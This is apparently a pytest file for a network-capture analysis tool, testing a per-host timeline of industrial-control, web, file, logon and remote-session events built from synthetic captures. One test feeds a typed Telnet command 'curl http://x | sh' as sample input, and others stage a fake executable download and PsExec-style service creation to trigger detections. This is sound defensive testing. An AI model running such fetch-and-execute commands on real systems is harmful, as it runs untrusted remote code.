"""--timeline -ip: what one host did and what was done to it, in time order,
as the reports that read each protocol tell it."""

from __future__ import annotations

import base64
from pathlib import Path
from types import SimpleNamespace as NS

import pytest
from ot_talk import CLIENT, DEVICE, OTHER, T0, dnp3_ask, dnp3_say, save, tcp, udp

from pcapper import timeline
from pcapper.cli import _parse_timeline_categories
from pcapper.reporting import render_timeline_summary, set_verbose_output
from pcapper.timeline import TimelineEvent, TimelineSummary, analyze_timeline, categories_named, merge_timeline_summaries, timeline_categories

PUBLIC = "93.184.216.34"


def _rows(folder, *talks, host: str = CLIENT, only: str = "", name: str = "talk.pcap", **how) -> list[tuple]:
    """Each event as (what, peer, it came from there, detail, how often)."""
    summary = analyze_timeline(save(folder, *talks, name=name), host, show_status=False, **how)
    assert not summary.errors
    return [(event.what, event.peer, event.inbound, event.detail, event.count) for event in summary.events if not only or event.category == only]


def _http(*pages: tuple[str, bytes, bytes], headers: str = "", at: float = T0, client: str = CLIENT, device: str = DEVICE, sport: int = 40_000) -> list:
    said = []
    for page, kind, body in pages:
        said.append(("c", f"GET {page} HTTP/1.1\r\nHost: plant.example\r\n{headers}\r\n".encode()))
        said.append(("d", b"HTTP/1.1 200 OK\r\nContent-Type: " + kind + b"\r\nContent-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body))
    return tcp(80, said, at=at, client=client, device=device, sport=sport)


# ---- devices ----


def test_a_change_to_a_device_is_told_from_both_ends(tmp_path) -> None:
    order = b"\x0c\x01\x17\x01\x05\x03\x01" + bytes(9)  # latch on output 5
    talk = tcp(20000, [dnp3_ask(0, 5, order), dnp3_say(0, order)])
    assert _rows(tmp_path, talk, only="DNP3") == [("Point switched", DEVICE, False, "outstation 4 output 5: latch on; accepted", 1)]
    assert _rows(tmp_path, talk, only="DNP3", host=DEVICE) == [("Point switched", CLIENT, True, "outstation 4 output 5: latch on; accepted", 1)]


def _modbus(number: int, pdu: bytes) -> bytes:
    return number.to_bytes(2, "big") + b"\0\0" + (len(pdu) + 1).to_bytes(2, "big") + b"\1" + pdu


def test_other_requests_are_told_once(tmp_path) -> None:
    said = [("c", _modbus(1, b"\x06\0\x10\0\x2a")), ("d", _modbus(1, b"\x06\0\x10\0\x2a"))]
    for number in range(2, 9):
        said += [("c", _modbus(number, b"\x03\0\0\0\1")), ("d", _modbus(number, b"\x03\2\0\7"))]
    assert _rows(tmp_path, tcp(502, said), only="Modbus") == [
        ("Registers written", DEVICE, False, "register 16: 42, unit 1; accepted", 1), ("Read Holding Registers", DEVICE, False, "", 7)]


def test_a_clients_port_that_a_device_could_have_is_no_device(tmp_path) -> None:
    talks = [udp(53, [("c", b"\0\1query"), ("d", b"\0\1reply")], sport=44818), tcp(9000, [("c", b"hello"), ("d", b"\x65\0world")], sport=44818, at=T0 + 60)]
    kinds = {event.category for event in analyze_timeline(save(tmp_path, *talks), CLIENT, show_status=False).events}
    assert kinds == {"Connection"}


# ---- connections ----


def test_connections_say_how_they_went(tmp_path) -> None:
    from scapy.all import IP, TCP, Ether

    def syn(port: int, answer: str = "", sport: int = 50_000) -> list:
        there = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02") / IP(src=CLIENT, dst=OTHER) / TCP(sport=sport, dport=port, flags="S", seq=1)
        back = Ether(src="02:00:00:00:00:02", dst="02:00:00:00:00:01") / IP(src=OTHER, dst=CLIENT) / TCP(sport=port, dport=sport, flags=answer, seq=0, ack=2)
        there.time, back.time = T0 + 100, T0 + 100.1
        return [there, back] if answer else [there]

    rows = _rows(tmp_path, tcp(443, [("c", b"x" * 40)]), syn(22, "RA"), syn(23), only="Connection")
    assert [(what, peer, inbound, detail.partition(",")[0]) for what, peer, inbound, detail, _count in rows] == [
        ("Connected", f"{DEVICE}:443", False, "HTTPS"), ("Connection refused", f"{OTHER}:22", False, "SSH"),
        ("Connection without answer", f"{OTHER}:23", False, "Telnet")]
    # Many ports of one host are one event, and so is one port of many hosts.
    scan = [frame for port in range(1000, 1030) for frame in syn(port)]
    ((what, peer, _inbound, detail, count),) = _rows(tmp_path, scan, only="Connection", name="scan.pcap")
    assert (what, peer, count) == ("Connection without answer", OTHER, 30) and detail.startswith("TCP/1000, TCP/1001, TCP/1002 +27, ")


def test_a_connection_that_the_host_took(tmp_path) -> None:
    ((what, peer, inbound, detail, _count),) = _rows(tmp_path, tcp(445, [("c", b"x" * 40)]), only="Connection", host=DEVICE)
    assert (what, peer, inbound) == ("Connected", CLIENT, True) and detail.startswith("port 445, SMB, ") and "received" in detail


# ---- the web, files, logons ----


def test_requests_for_one_page_are_one_event_without_what_they_ask(tmp_path) -> None:
    pages = [("/status?token=made-up", b"text/plain", b"ok")] * 5
    assert _rows(tmp_path, _http(*pages), only="HTTP") == [("Web request", DEVICE, False, "GET plant.example/status?… -> 200", 5)]
    assert _rows(tmp_path, _http(*pages), only="HTTP", host=DEVICE)[0][:3] == ("Web request", CLIENT, True)


def test_a_file_says_more_than_the_request_for_it(tmp_path) -> None:
    program = b"MZ" + bytes(58) + (64).to_bytes(4, "little") + b"PE\0\0" + bytes(400)
    path = save(tmp_path, _http(("/tools/setup.exe", b"application/octet-stream", program), ("/page.css", b"text/css", b"a{}"), ("/news", b"text/html", b"<html>")))
    events = analyze_timeline(path, CLIENT, show_status=False).events
    (file,) = [event for event in events if event.category == "File Transfer" and event.detail.startswith("setup.exe")]
    assert (file.what, file.inbound, file.weight, file.packet > 0) == ("File received", True, 0, True) and "EXE/DLL" in file.detail
    weights = {event.detail.split("/")[-1].split(" ")[0]: event.weight for event in events if event.category == "HTTP"}
    assert weights == {"setup.exe": 4, "page.css": 4, "news": 2}


def test_logons_name_the_account_and_never_the_secret(tmp_path) -> None:
    def ftp(secret: str, answer: bytes, sport: int, at: float) -> list:
        return tcp(21, [("d", b"220 ready\r\n"), ("c", b"USER operator\r\n"), ("d", b"331 go on\r\n"), ("c", f"PASS {secret}\r\n".encode()), ("d", answer)],
                   sport=sport, at=at)

    word = base64.b64encode(b"operator:made-up-web").decode()
    path = save(tmp_path, ftp("made-up-1", b"530 no\r\n", 40_001, T0), ftp("made-up-2", b"530 no\r\n", 40_002, T0 + 20), ftp("made-up-3", b"230 in\r\n", 40_003, T0 + 40),
                _http(("/admin", b"text/plain", b"ok"), headers=f"Authorization: Basic {word}\r\n", at=T0 + 60))
    summary = analyze_timeline(path, CLIENT, show_status=False)
    assert [(event.what, event.detail, event.count) for event in summary.events if event.category == "Credentials"] == [
        ("Logon refused", "FTP, operator", 2), ("Logon accepted", "FTP, operator", 1), ("Logon", "HTTP, operator: answered HTTP 200", 1)]
    text = render_timeline_summary(summary) + repr(summary.events)
    assert "made-up" not in text and word not in text


# ---- findings ----


def _malware(folder) -> TimelineSummary:
    program = b"MZ" + bytes(58) + (64).to_bytes(4, "little") + b"PE\0\0" + bytes(400)
    talks = [_http(("/a.exe", b"application/octet-stream", program), device=PUBLIC), tcp(443, [("c", b"x" * 40)], at=T0 + 90)]
    return analyze_timeline(save(folder, *talks), CLIENT, show_status=False)


def test_findings_that_name_the_host_and_what_they_say_of_its_peers(tmp_path) -> None:
    summary = _malware(tmp_path)
    assert "Executable received from a public host" in {row["summary"] for row in summary.detections}
    marked = {event.peer.partition(":")[0]: event.finding for event in summary.events}
    assert marked == {PUBLIC: "high", DEVICE: ""}
    text = render_timeline_summary(summary)
    assert f"name {CLIENT} · " in text or f"names {CLIENT} · " in text
    assert "! the peer stands in a HIGH finding" in text and "HIGH" in text.splitlines()[3]


def test_categories_choose_events_and_findings(tmp_path) -> None:
    path = save(tmp_path, _http(("/news", b"text/html", b"<html>")), tcp(443, [("c", b"x" * 40)], at=T0 + 90))
    kinds = lambda **how: {event.category for event in analyze_timeline(path, CLIENT, show_status=False, **how).events}  # noqa: E731
    assert kinds(categories={"HTTP"}) == {"HTTP"} and "HTTP" not in kinds(categories={"HTTP"}, invert_categories=True)
    assert "Connection" in kinds(categories={"HTTP"}, invert_categories=True)


def test_category_names() -> None:
    assert categories_named("file transfer") == ("File Transfer",) and categories_named("SRTP") == ("GE SRTP",)
    assert categories_named("ENIP") == ("EtherNet/IP", "CIP") and categories_named("recon") == ("Scan",) and not categories_named("nonsense")
    assert {"DNS", "Kerberos", "ADS/AMS", "KNXnet/IP", "Remote access"} <= set(timeline_categories())
    assert _parse_timeline_categories("dns, modbus,nonsense") == ({"DNS", "Modbus"}, False, ["nonsense"])
    assert _parse_timeline_categories("false") == (None, True, [])
    assert _parse_timeline_categories("nonsense") == (set(), False, ["nonsense"]) and _parse_timeline_categories(" ,") == (None, True, [])


def test_an_analysis_that_fails_costs_only_its_own_events(tmp_path, monkeypatch: pytest.MonkeyPatch) -> None:
    def broken(*_args, **_kwargs):
        raise ValueError("no such thing")

    monkeypatch.setattr(timeline, "analyze_dhcp", broken)
    summary = analyze_timeline(save(tmp_path, tcp(443, [("c", b"x" * 40)])), CLIENT, show_status=False)
    assert summary.errors == ["DHCP: stopped by an error (ValueError: no such thing)"] and [event.what for event in summary.events] == ["Connected"]


# ---- the report ----


def _made(count: int) -> TimelineSummary:
    events = [TimelineEvent(T0 + n, "HTTP" if n % 2 else "Commands", f"Event {n}", DEVICE, detail="x", weight=2 if n % 2 else 0) for n in range(count)]
    return TimelineSummary(path=Path("made.pcap"), target_ip=CLIENT, total_packets=count, events=events, peers=timeline.Counter({DEVICE: count}), first_seen=T0, last_seen=T0 + count,
                           activity=timeline.Counter(range(count)))


def test_the_default_view_keeps_the_events_that_say_most_in_time_order() -> None:
    text = render_timeline_summary(_made(200), limit=120)
    rows = [int(line.split("Event ")[1].split()[0]) for line in text.splitlines() if "Event " in line]
    assert rows == sorted(rows) and set(range(0, 200, 2)) <= set(rows) and len(rows) == 120
    assert "the 120 of 200 events that say most" in text and "80 more events" in text and "1 internal peer" in text
    set_verbose_output(True)
    try:
        whole = render_timeline_summary(_made(200), limit=120)
    finally:
        set_verbose_output(False)
    assert whole.count("Event ") >= 200 and "more events" not in whole


def test_a_host_that_is_not_there(tmp_path) -> None:
    summary = analyze_timeline(save(tmp_path, tcp(443, [("c", b"x")])), "192.0.2.99", show_status=False)
    assert "no packet from or to 192.0.2.99 in this capture" in render_timeline_summary(summary)


def test_several_captures_are_one_timeline() -> None:
    one, two = _made(4), _made(3)
    merged = merge_timeline_summaries([one, two])
    assert (len(merged.events), merged.total_packets, merged.peers[DEVICE], sum(merged.activity.values())) == (7, 7, 7, 7)
    assert [event.ts for event in merged.events] == sorted(event.ts for event in one.events + two.events)
    assert merge_timeline_summaries([one]) is one


def test_long_captures_are_counted_in_wider_spans(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(timeline, "_BARS", 10)
    counter, span = timeline.Counter(), 1.0
    for second in range(100):
        counter, span = timeline._add(counter, span, float(second))
    assert span == 16.0 and len(counter) <= 10 and sum(counter.values()) == 100


def _told(rows) -> list[tuple]:
    return [(row.category, row.what, row.peer, row.inbound, row.detail, row.count, row.weight) for row in rows]


def test_mails_and_calls() -> None:
    mail = {"client": CLIENT, "server": PUBLIC, "port": 25, "fetched": False, "sender": "a@plant.example", "envelope_from": "", "recipients": ["b@x.example", "c@x.example", "d@x.example"],
            "refused": [], "to": "", "subject": "Report", "attachments": [NS(name="x.zip")], "outcome": "accepted", "problems": [], "ts": T0, "packet": 9}
    fetched = {**mail, "server": OTHER, "port": 110, "fetched": True, "recipients": [], "to": "a@plant.example", "attachments": [], "problems": ["Script sent by mail"]}
    summary = NS(messages=[NS(**mail), NS(**fetched)])
    assert _told(timeline._mails(summary, CLIENT)) == [
        ("Email", "Mail sent", f"{PUBLIC}:25", False, 'a@plant.example to b@x.example, c@x.example +1, "Report", with x.zip: accepted', 1, 2),
        ("Email", "Mail fetched", f"{OTHER}:110", False, 'a@plant.example to a@plant.example, "Report"', 1, 0)]
    assert [(row.peer, row.inbound) for row in timeline._mails(summary, OTHER)] == [(CLIENT, True)]
    call = NS(caller=OTHER, callee=CLIENT, from_user="1001", to_user="1002", result="answered", talk_seconds=75.0, first_seen=T0, packet=3)
    assert _told(timeline._calls(NS(calls=[call]), CLIENT)) == [("VoIP", "Call", OTHER, True, "1001 to 1002: answered, 1m 15s", 1, 2)]


def test_how_remote_sessions_went() -> None:
    ssh = NS(connections=[NS(client=OTHER, server=CLIENT, server_port=2222, logon=logon, refused_count=count) for logon, count in (("refused", 6), ("accepted, by key", 0), ("not readable", 0))])
    rdp = NS(connections=[NS(client=OTHER, server=CLIENT, server_port=3389, logon="accepted", account="bob"), NS(client=OTHER, server=DEVICE, server_port=3389, logon="refused", account="")])
    winrm = NS(sessions=[NS(client=CLIENT, server=DEVICE, port=5985, account="LAB\\eve", accepted_count=1, refused_count=2)])
    access = NS(sessions=[NS(client_ip=OTHER, server_ip=CLIENT, port=23, proto="Telnet")])
    assert timeline._sessions(CLIENT, access, ssh, rdp, winrm) == {
        (OTHER, CLIENT, 23): "Telnet", (OTHER, CLIENT, 2222): "SSH, logon refused (6 times), logon accepted by key", (OTHER, CLIENT, 3389): "RDP, logon accepted as bob",
        (CLIENT, DEVICE, 5985): "WinRM, logon accepted as LAB\\eve, logon refused as LAB\\eve (2 times)"}
    assert timeline._sessions(CLIENT, None, None, None, None) == {}


def test_kerberos_beside_the_credentials() -> None:
    """A logon that --creds tells isn't told twice; that of a computer says little."""
    row = {"client": CLIENT, "kdc": DEVICE, "refused_count": 0, "reasons": timeline.Counter(), "first_seen": T0, "last_seen": T0 + 5}
    use = {"client": CLIENT, "server": DEVICE, "account": "bob@LAB", "carrier": "SMB", "accepted_count": 2, "refused_count": 0, "first_seen": T0, "last_seen": T0 + 1}
    summary = NS(logons=[NS(account="bob@LAB", granted_count=1, **row), NS(account="PC1$@LAB", granted_count=2, **row),
                         NS(account="eve@LAB", granted_count=0, **{**row, "refused_count": 3, "reasons": timeline.Counter({"wrong password": 3})})],
                 uses=[NS(**use), NS(**{**use, "last_seen": T0 + 9}), NS(**{**use, "account": ""})])
    assert _told(timeline._tickets(summary, CLIENT, {(CLIENT, "bob@lab")})) == [
        ("Kerberos", "Logon accepted", DEVICE, False, "Kerberos, PC1$@LAB", 2, 4),
        ("Kerberos", "Logon refused", DEVICE, False, "Kerberos, eve@LAB: wrong password", 3, 1),
        ("Kerberos", "Ticket used", DEVICE, False, "SMB, bob@LAB", 4, 3)]


def test_commands_typed_over_telnet() -> None:
    said = [NS(client=OTHER, server=CLIENT, command=command, ts=T0 + n, packet=n) for n, command in enumerate(("ls  -la", "curl http://x | sh", "ls -la", "z" * 200))]
    told = list(timeline._typed(NS(commands=said), CLIENT, {1}))
    assert [(row.detail[:8], row.count, row.inbound, row.packet) for row in told] == [("ls -la", 2, True, 0), ("zzzzzzzz", 1, True, 3)] and len(told[1].detail) == 70


def test_the_kinds_chosen_are_named(tmp_path) -> None:
    path = save(tmp_path, _http(("/a", b"text/html", b"x")))
    chosen = analyze_timeline(path, CLIENT, show_status=False, categories={"DNS"})
    assert chosen.kinds == "only DNS" and "no finding names 10.0.0.5 among these events" in render_timeline_summary(chosen)
    assert analyze_timeline(path, CLIENT, show_status=False, categories={"HTTP", "DNS"}, invert_categories=True).kinds == "without DNS, HTTP"
    assert "among these events" not in render_timeline_summary(analyze_timeline(path, CLIENT, show_status=False))


def test_files_changed_over_ftp(tmp_path) -> None:
    said = [("d", b"220 ready\r\n"), ("c", b"USER op\r\n"), ("d", b"331 go on\r\n"), ("c", b"PASS made-up\r\n"), ("d", b"230 in\r\n"),
            ("c", b"DELE /log.txt\r\n"), ("d", b"250 done\r\n"), ("c", b"DELE /etc/x\r\n"), ("d", b"550 no\r\n")]
    rows = [(event.what, event.peer, event.detail) for event in analyze_timeline(save(tmp_path, tcp(21, said)), CLIENT, show_status=False).events if event.category == "FTP"]
    assert len(rows) == 1 + ("refused" in str(rows)) and rows[0][1] == DEVICE and "/log.txt" in rows[0][2]


def test_changes_over_ldap_rpc_and_snmp() -> None:
    ends = {"client": CLIENT, "server": DEVICE}
    ldap = NS(changes=[NS(ts=T0, packet=4, what="Attribute written", target="CN=bob", detail="logon script", outcome="accepted", **ends)])
    rpc = NS(acts=[NS(ts=T0 + n, packet=n, what="Service created", detail="PSEXESVC", outcome="accepted", **ends) for n in (9, 7)]
             + [NS(ts=T0, packet=1, what="Service created", detail="x", outcome="", client=OTHER, server=DEVICE)])
    snmp = NS(changes=[NS(ts=T0, packet=2, manager=OTHER, agent=CLIENT, name="sysName", value="b", before="a", outcome="accepted")])
    told = [*timeline._deeds(ldap, CLIENT, "LDAP", timeline._ldap_changes), *timeline._deeds(rpc, CLIENT, "RPC", timeline._rpc_acts),
            *timeline._deeds(snmp, CLIENT, "SNMP", timeline._snmp_changes)]
    assert _told(told) == [("LDAP", "Attribute written", DEVICE, False, "CN=bob, logon script; accepted", 1, 1), ("RPC", "Service created", DEVICE, False, "PSEXESVC; accepted", 2, 1),
                           ("SNMP", "Setting changed", OTHER, True, "sysName = b (was a); accepted", 1, 1)]
    assert (told[1].packet, told[1].ts, told[1].last) == (7, T0 + 7, T0 + 9)


def test_everyday_connections_say_less() -> None:
    names = {"20.10.31.115": ["www.msftconnecttest.com"], PUBLIC: ["odd.example"], "93.184.216.35": []}
    def weight(**what) -> int:
        return timeline._everyday(TimelineEvent(**{"ts": T0, "category": "Connection", "what": "Connected", "peer": "20.10.31.115:443", **what}), names).weight
    assert weight() == 4 and weight(peer=f"{PUBLIC}:443") == weight(peer="93.184.216.35:443") == weight(inbound=True) == weight(category="HTTP") == weight(finding="high") == 3
